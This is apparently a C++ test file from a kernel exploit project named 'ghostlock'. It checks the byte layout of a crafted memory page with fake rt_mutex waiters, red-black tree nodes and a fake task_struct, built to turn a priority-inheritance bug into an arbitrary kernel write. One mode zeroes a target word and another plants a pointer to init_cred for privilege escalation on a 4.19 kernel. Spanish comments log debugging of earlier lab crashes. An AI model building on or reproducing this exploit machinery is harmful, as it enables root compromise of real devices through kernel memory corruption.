#include "memory/payload_builder.h"

#include <cstdio>
#include <cstring>

using namespace ghostlock;

namespace {
    uint64_t qword(const unsigned char *page, size_t off) {
        uint64_t value;
        memcpy(&value, page + off, sizeof(value));
        return value;
    }

    uint32_t dword(const unsigned char *page, size_t off) {
        uint32_t value;
        memcpy(&value, page + off, sizeof(value));
        return value;
    }
} // namespace

int32_t main(void) {
    if (!ghostlock::memory::payload_builder_fixed_vector_test()) {
        fputs("payload builder fixed-vector comparison failed\n", stderr);
        return 1;
    }
    puts("payload builder request/layout vectors passed");

    /* ---- Design L alias craft page (data/alias-delivery-plan.md §2.5):
     * pinned element offsets, LOCK = 0, page qword0 = 0. TFY 4.19 compact
     * vectors (task offsets = gen_tfy_profile.py's measured dict). ---- */
    {
        constexpr uintptr_t kCraftAlias = 0xffffffc912aa0000ULL;
        constexpr uintptr_t kTarget = 0xffffffc911bb1000ULL;
        unsigned char page[4096];
        const memory::WriteRequest request =
            memory::WriteRequest::make(kTarget, memory::WriteMode::Zero, false);
        memory::AliasCraftInputs inputs{};
        inputs.craft_alias = kCraftAlias;
        inputs.init_cred_alias = 0xffffffc92000c748ULL;
        inputs.waiter_task = 0xffffffc930001000ULL;
        inputs.task_group = 0xffffffc940001000ULL;
        inputs.pi_top_task = inputs.waiter_task;
        inputs.ft_prio_off = 0x144;
        inputs.ft_nprio_off = 0x14c;
        inputs.ft_tg_off = 0x930;
        inputs.ft_pi_lock_off = 0x94c;
        inputs.ft_pi_wait_off = 0x958;
        inputs.ft_pi_top_off = 0x968;
        inputs.ft_pi_blocked_off = 0x970;
        inputs.compact = 1;
        inputs.legacy_waiter_layout = true;
        inputs.fake_task_prio = 120;
        inputs.fake_waiter_prio = 140;

        memory::PayloadWriteLayout layout{};
        if (!memory::build_alias_craft_page(page, sizeof(page), request,
                                            inputs, &layout)) {
            fputs("alias craft page build rejected\n", stderr);
            return 1;
        }

        /* LOCK element @+0x000: spinlock 0 keeps the page's first qword at 0
         * (the holder's LANDED detector polls it). */
        if (qword(page, 0x000) != 0 || dword(page, 0x000) != 0) {
            fputs("alias craft LOCK element is not zero\n", stderr);
            return 1;
        }
        if (qword(page, 0x008) != kCraftAlias + 0x300 ||
            qword(page, 0x010) != kCraftAlias + 0x300 ||
            qword(page, 0x018) != ((kCraftAlias + 0x400) | 1u)) {
            fputs("alias craft LOCK next/prev/task mismatch\n", stderr);
            return 1;
        }
        /* W0 compact waiter @+0x300: tree {1,0,0} — __rb_parent_color =
         * parent NULL | RB_BLACK (bit0=1; RB_RED=0). La v18.15/b2-M usaba 2
         * creyéndolo negro: 2 = RAÍZ ROJA y el insert-fixup de ____rb_insert
         * (lib/rbtree.c) deref'ea gparent = pc crudo = 2 → 0x12 (root cause
         * de los bites #18/#19, lab v18.18d). Con 1 el fixup corta en
         * rb_is_black(parent). */
        if (qword(page, 0x300) != 1 || qword(page, 0x308) != 0 ||
            qword(page, 0x310) != 0) {
            fputs("alias craft tree_entry mismatch\n", stderr);
            return 1;
        }
        if (qword(page, 0x318) != kCraftAlias + 0x100 ||
            qword(page, 0x320) != 0 || qword(page, 0x328) != kTarget) {
            fputs("alias craft pi_tree entry mismatch\n", stderr);
            return 1;
        }
        if (qword(page, 0x330) != inputs.waiter_task ||
            qword(page, 0x338) != kCraftAlias) {
            fputs("alias craft waiter task/lock mismatch\n", stderr);
            return 1;
        }
        if (dword(page, 0x340) != 140 || qword(page, 0x348) != 0) {
            fputs("alias craft 4.19 waiter prio/deadline mismatch\n", stderr);
            return 1;
        }
        /* RIGHT @+0x3C0 / LEFT @+0x3E0: {parent = target - 8, 0, 0}. */
        for (const size_t off : {0x3C0u, 0x3E0u}) {
            if (qword(page, off) != kTarget - 8 || qword(page, off + 8) != 0 ||
                qword(page, off + 0x10) != 0) {
                fputs("alias craft sibling node mismatch\n", stderr);
                return 1;
            }
        }
        /* FAKE_TASK @+0x400: planted fields at the profile offsets. */
        if (dword(page, 0x400 + 0x68) != 0x100 ||
            dword(page, 0x400 + 0x144) != 120 ||
            dword(page, 0x400 + 0x14c) != 120 ||
            dword(page, 0x400 + 0x94c) != 0 ||
            qword(page, 0x400 + 0x958) != 0 ||
            qword(page, 0x400 + 0x960) != 0 ||
            qword(page, 0x400 + 0x930) != inputs.task_group ||
            qword(page, 0x400 + 0x968) != inputs.pi_top_task ||
            qword(page, 0x400 + 0x970) != 0) {
            fputs("alias craft fake_task fields mismatch\n", stderr);
            return 1;
        }
        /* W1 (Zero) never requests the credential copy; the CRED slot and the
         * unwritten regions stay zero. */
        if (layout.needs_credential_copy || qword(page, 0x200) != 0) {
            fputs("alias craft unexpected credential copy\n", stderr);
            return 1;
        }
        if (layout.parent != kTarget - 8 || layout.right != kCraftAlias + 0x100 ||
            layout.left != 0 || layout.fops != kCraftAlias + 0x100) {
            fputs("alias craft layout mismatch\n", stderr);
            return 1;
        }
        puts("alias craft page vectors passed");
    }

    /* ---- W2 image-VA Credential mode (data/w2-image-va-plan.md): with a
     * raw cred pointer (runtime image-VA of init_cred) the alias craft page is
     * built and layout.right carries that value; CRED slot stays zero. ---- */
    {
        constexpr uintptr_t kCraftAlias = 0xffffffc912aa0000ULL;
        constexpr uintptr_t kTarget = 0xffffffc911bb1870ULL;
        constexpr uintptr_t kInitCredRaw = 0xffffffadfda8a750ULL;
        unsigned char page[4096];
        const memory::WriteRequest request =
            memory::WriteRequest::make(kTarget, memory::WriteMode::Credential, false);
        memory::AliasCraftInputs inputs{};
        inputs.craft_alias = kCraftAlias;
        inputs.init_cred_alias = kInitCredRaw;
        inputs.waiter_task = kCraftAlias + 0x400;
        inputs.task_group = kCraftAlias + 0x400;
        inputs.pi_top_task = inputs.waiter_task;
        inputs.ft_prio_off = 0x144;
        inputs.ft_nprio_off = 0x14c;
        inputs.ft_tg_off = 0x930;
        inputs.ft_pi_lock_off = 0x94c;
        inputs.ft_pi_wait_off = 0x958;
        inputs.ft_pi_top_off = 0x968;
        inputs.ft_pi_blocked_off = 0x970;
        inputs.compact = 1;
        inputs.legacy_waiter_layout = true;
        inputs.fake_task_prio = 120;
        inputs.fake_waiter_prio = 140;
        memory::PayloadWriteLayout layout{};
        if (!memory::build_alias_craft_page(page, sizeof(page), request,
                                            inputs, &layout)) {
            fputs("alias craft rejected W2 raw-image-VA credential\n", stderr);
            return 1;
        }
        if (!layout.needs_credential_copy || layout.right != kInitCredRaw ||
            layout.fops != kCraftAlias + 0x200 || layout.parent != kTarget - 8 ||
            qword(page, 0x318) != kInitCredRaw || qword(page, 0x320) != 0 ||
            qword(page, 0x328) != kTarget || qword(page, 0x200) != 0) {
            fputs("alias craft W2 credential layout mismatch\n", stderr);
            return 1;
        }
        puts("alias craft W2 credential vector passed");
    }

    /* ---- Rejection vectors: geometry past the one-page image, and a
     * credential request with no cred value (init_cred_alias == 0). ---- */
    {
        unsigned char page[4096];
        const memory::WriteRequest zero =
            memory::WriteRequest::make(0xffffffc911bb1000ULL, memory::WriteMode::Zero, false);
        memory::AliasCraftInputs inputs{};
        inputs.craft_alias = 0xffffffc912aa0000ULL;
        inputs.compact = 1;
        inputs.legacy_waiter_layout = true;
        inputs.fake_task_prio = 120;
        inputs.fake_waiter_prio = 140;
        inputs.ft_pi_blocked_off = 0xc00; /* 0x400 + 0xc00 + 8 > 4096 */
        memory::PayloadWriteLayout layout{};
        if (memory::build_alias_craft_page(page, sizeof(page), zero, inputs, &layout)) {
            fputs("alias craft accepted out-of-page geometry\n", stderr);
            return 1;
        }

        const memory::WriteRequest cred =
            memory::WriteRequest::make(0xffffffc911bb1000ULL, memory::WriteMode::Credential, false);
        inputs.ft_pi_blocked_off = 0x970;
        if (memory::build_alias_craft_page(page, sizeof(page), cred, inputs, &layout)) {
            fputs("alias craft accepted a credential copy\n", stderr);
            return 1;
        }
        puts("alias craft rejection vectors passed");
    }
    return 0;
}
